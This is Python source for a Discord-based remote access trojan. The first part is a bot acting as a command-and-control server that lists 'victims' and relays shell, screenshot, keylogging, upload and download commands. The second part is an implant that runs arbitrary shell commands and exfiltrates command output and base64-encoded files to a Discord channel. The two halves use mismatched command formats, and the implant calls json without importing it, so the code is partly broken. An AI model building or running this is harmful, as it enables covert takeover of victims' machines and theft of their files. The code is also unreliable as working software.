import os
import discord
from discord.ext import commands
from dotenv import load_dotenv

load_dotenv()

BOT_TOKEN = os.getenv("BOT_TOKEN")
CHANNEL_ID = int(os.getenv("CHANNEL_ID"))

intents = discord.Intents.default()
intents.message_content = True

bot = commands.Bot(command_prefix="!", intents=intents)

# Simple victim registry: {victim_id: last_seen_timestamp}
victims = {}


@bot.event
async def on_ready():
    print(f"[C2] Logged in as {bot.user} — prefix '!'")
    channel = bot.get_channel(CHANNEL_ID)
    await channel.send(
        "🟢 **C2 online** — commands: `!victims !shell !sysinfo !screenshot !download !upload !keylog`"
    )


@bot.event
async def on_message(message):
    # Track heartbeats / identities reported by victims
    if message.author.bot and message.embeds:
        for e in message.embeds:
            if e.title and e.title.startswith("HEARTBEAT"):
                vid = e.title.split("|")[1].strip()
                victims[vid] = message.created_at.timestamp()
                return
    await bot.process_commands(message)


@bot.command()
async def victims(ctx):
    """List seen victims."""
    if not victims:
        await ctx.send("No victims seen yet.")
        return
    lines = [f"`{vid}` — last seen <t:{int(ts)}:R>" for vid, ts in victims.items()]
    await ctx.send("**Known victims:**\n" + "\n".join(lines))


@bot.command()
async def shell(ctx, victim_id: str, *, command: str):
    """!shell victim-01 whoami"""
    await ctx.send(f"`!cmd {victim_id} shell {command}`")


@bot.command()
async def sysinfo(ctx, victim_id: str):
    """!sysinfo victim-01"""
    await ctx.send(f"`!cmd {victim_id} sysinfo`")


@bot.command()
async def screenshot(ctx, victim_id: str):
    """!screenshot victim-01"""
    await ctx.send(f"`!cmd {victim_id} screenshot`")


@bot.command()
async def download(ctx, victim_id: str, remote_path: str):
    """Download a file FROM victim: !download victim-01 C:\\Users\\x\\file.txt"""
    await ctx.send(f"`!cmd {victim_id} download {remote_path}`")


@bot.command()
async def upload(ctx, victim_id: str, remote_path: str, *, url: str):
    """Upload a file TO victim: !upload victim-01 file.exe https://cdn.../file.exe"""
    await ctx.send(f"`!cmd {victim_id} upload {url} {remote_path}`")


@bot.command()
async def keylog(ctx, victim_id: str, action: str):
    """!keylog victim-01 start|stop|dump"""
    await ctx.send(f"`!cmd {victim_id} keylog {action}`")


bot.run(BOT_TOKEN)


import requests, subprocess, base64, time, uuid, os, platform, socket

BOT_TOKEN = "YOUR_BOT_TOKEN"  # see note below
API = "https://discord.com/api/v10"
HEADERS = {"Authorization": f"Bot {BOT_TOKEN}"}
SESSION_ID = str(uuid.uuid4())
CONTROL_CHANNEL = "111111111111111111"
RESULT_CHANNEL = "222222222222222222"  # channel the bot posts results to


def api(method, path, **kw):
    r = requests.request(method, API + path, headers=HEADERS, **kw)
    r.raise_for_status()
    return r.json() if r.text else None


def send(content):
    api(
        "POST", f"/channels/{RESULT_CHANNEL}/messages", json={"content": content[:1900]}
    )


def register():
    host = socket.gethostname()
    send(f"`REG` `{SESSION_ID[:8]}` {host} {platform.system()} {platform.release()}")


def fetch_tasks():
    msgs = api("GET", f"/channels/{CONTROL_CHANNEL}/messages?limit=20")
    tasks = []
    for m in reversed(msgs):
        c = m.get("content", "")
        if not c.startswith(f"{SESSION_ID}:"):
            continue
        try:
            tasks.append(json.loads(c.split(":", 1)[1]))
        except Exception:
            pass
    return tasks


def run_shell(cmd):
    try:
        out = subprocess.check_output(
            cmd, shell=True, stderr=subprocess.STDOUT, timeout=60
        )
    except subprocess.CalledProcessError as e:
        out = e.output
    except Exception as e:
        out = str(e).encode()
    return out.decode(errors="replace")


def handle(task):
    tid = task.get("id", "?")
    t = task.get("type")
    if t == "exec":
        out = run_shell(task["payload"])
        send(f"`OUT` `{tid[:8]}`\n```{out[:1500]}```")
    elif t == "download":
        path = task["payload"]
        try:
            data = open(path, "rb").read()
            if len(data) < 6_000_000:
                b64 = base64.b64encode(data).decode()
                # post as a series of chunks
                send(f"`FILE` `{os.path.basename(path)}` ```{b64[:1500]}```")
                for i in range(1500, len(b64), 1500):
                    send(f"```{b64[i:i+1500]}```")
            else:
                send(f"`FILE` too large ({len(data)} bytes)")
        except Exception as e:
            send(f"`ERR` {e}")


def main():
    register()
    while True:
        for t in fetch_tasks():
            handle(t)
            # mark consumed by editing? Simplest: keep track of ids seen
        time.sleep(3)
